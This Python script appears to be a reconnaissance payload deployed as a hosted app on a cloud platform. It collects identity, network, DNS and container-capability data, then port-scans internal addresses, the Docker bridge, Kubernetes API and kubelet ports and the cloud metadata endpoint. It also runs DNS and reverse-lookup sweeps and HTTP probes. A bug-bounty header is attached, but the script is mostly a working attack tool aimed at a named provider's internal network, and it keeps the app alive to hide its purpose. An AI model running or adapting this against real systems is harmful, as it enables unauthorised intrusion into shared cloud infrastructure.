import socket, ssl, os, sys, time, threading, urllib.request, subprocess

M = "TWRT"
def p(*a):
    print(M, *a, flush=True)

def sh(cmd):
    try:
        return subprocess.run(["sh","-c",cmd], capture_output=True, timeout=10).stdout.decode()[:1500]
    except Exception as e:
        return "ERR %s" % e

def gw():
    try:
        for line in open('/proc/net/route').read().splitlines()[1:]:
            f = line.split()
            if f[1] == '00000000':
                return socket.inet_ntoa(bytes.fromhex(f[2])[::-1])
    except Exception:
        pass
    return None

p("ID", sh("id; hostname"))
p("IFACES", sh("ip -o addr 2>/dev/null || ifconfig 2>/dev/null").replace("\n"," | "))
p("ROUTE", sh("ip route 2>/dev/null || route -n").replace("\n"," | "))
p("RESOLV", open('/etc/resolv.conf').read().replace("\n"," | ") if os.path.exists('/etc/resolv.conf') else "none")
p("HOSTS", open('/etc/hosts').read().replace("\n"," | ") if os.path.exists('/etc/hosts') else "none")
p("MOUNTROOT", sh("grep -m3 -E 'kubelet|docker|containerd' /proc/self/mountinfo").replace("\n"," | "))
p("CAPS", sh("grep -E 'CapEff|Seccomp' /proc/self/status").replace("\n"," | "))

G = gw()
p("GATEWAY", G)

T = []
# known internal platform addresses (from prior chains)
for h in ["192.168.3.152"]:
    for pt in [80, 443, 8055]:
        T.append(("directus", h, pt))
T.append(("progtest", "192.168.4.72", 8000))
T.append(("progtest80", "192.168.4.72", 80))
for h in ["192.168.1.5","192.168.1.6","192.168.1.7","192.168.1.10"]:
    T.append(("int1", h, 80))
# node / host infra
if G:
    for pt in [22, 80, 443, 2375, 2376, 2379, 2019, 9100, 9000, 10250, 10255, 6443, 4243, 8500]:
        T.append(("gw", G, pt))
for pt in [22, 80, 443, 2375, 2019]:
    T.append(("docker0", "172.17.0.1", pt))
T.append(("meta", "169.254.169.254", 80))
T.append(("k8sapi", "10.96.0.1", 443))
T.append(("cni66", "10.66.0.1", 10250))

res = []
lk = threading.Lock()
def probe(name, host, port):
    t = time.time()
    try:
        s = socket.create_connection((host, port), timeout=2.5)
        s.close()
        out = "OPEN"
    except Exception as e:
        out = "%s:%s" % (type(e).__name__, str(e)[:40])
    with lk:
        p("TCP", name, "%s:%s" % (host, port), out, "%.2f" % (time.time()-t))
        if out == "OPEN":
            res.append((host, port))

ths = [threading.Thread(target=probe, args=t) for t in T]
for i in range(0, len(ths), 12):
    batch = ths[i:i+12]
    for th in batch: th.start()
    for th in batch: th.join()

# DNS reconnaissance through platform CoreDNS
for name in ["kubernetes.default.svc.cluster.local","buildkit-pods.default.svc.cluster.local",
             "content.timeweb.com","s3.twcstorage.ru","api.timeweb.cloud"]:
    try:
        p("DNS", name, socket.gethostbyname_ex(name)[2][:6])
    except Exception as e:
        p("DNS", name, "ERR %s" % str(e)[:40])

# PTR of own address and neighbours
try:
    myip = socket.gethostbyname(socket.gethostname())
except Exception:
    myip = None
p("MYIP", myip)
if myip:
    base = ".".join(myip.split(".")[:3])
    last = int(myip.split(".")[-1])
    for d in [0, 1, -1, 2, -2]:
        n = last + d
        if 0 < n < 255:
            a = "%s.%d" % (base, n)
            try:
                p("PTR", a, socket.gethostbyaddr(a)[0])
            except Exception as e:
                p("PTR", a, "ERR %s" % str(e)[:30])

# HTTP on open ones
for host, port in res:
    for path in ["/", "/server/health"]:
        url = "http://%s:%d%s" % (host, port, path)
        try:
            r = urllib.request.urlopen(urllib.request.Request(url, headers={"X-Bug-Bounty":"Beltas"}), timeout=4)
            b = r.read(300)
            p("HTTP", url, r.status, repr(b[:200]))
        except Exception as e:
            p("HTTP", url, "ERR %s:%s" % (type(e).__name__, str(e)[:80]))
p("DONE")

# keep the app alive
import http.server, socketserver
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(("0.0.0.0", int(os.environ.get("PORT", "3000"))), H) as httpd:
    httpd.serve_forever()
